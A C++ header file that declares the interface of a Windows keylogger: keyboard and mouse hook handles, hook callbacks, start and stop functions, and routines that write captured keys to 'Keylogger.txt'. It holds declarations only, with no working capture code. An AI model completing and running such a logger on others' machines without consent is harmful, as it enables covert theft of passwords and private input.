#ifndef __KEYLOGGER_H_
#define __KEYLOGGER_H_

#include <iostream>
#include <fstream>
#include <string>

#include <Windows.h>

#define DEBUG 1
#define DEFAULT_LOGGER_FILENAME "Keylogger.txt"

#define KEYBOARD_KEYLOG 1
#define MOUSE_KEYLOG 2
#define ALL_KEYLOG 0

/*  !!!
    Callback definition functions, 
    These functions will handle the keys/mouse information
*/


extern std::fstream logFile;
extern HHOOK keyboardHookHandle;
extern HHOOK mouseHookHandle;


void openKeyLogFile(std::string fileName);
void logKey(std::string keyInfo, BOOL Press);
void closeKeyLogFile();
INT8 startKeylogger(std::string fileName, UINT8 logDevice);
void stopKeylogger();

extern "C" LRESULT CALLBACK LoggerKeyboardProc(int nCode, WPARAM wParam, LPARAM lParam);
extern "C" LRESULT CALLBACK LoggerMouseProc(int nCode, WPARAM wParam, LPARAM lParam);

#endif
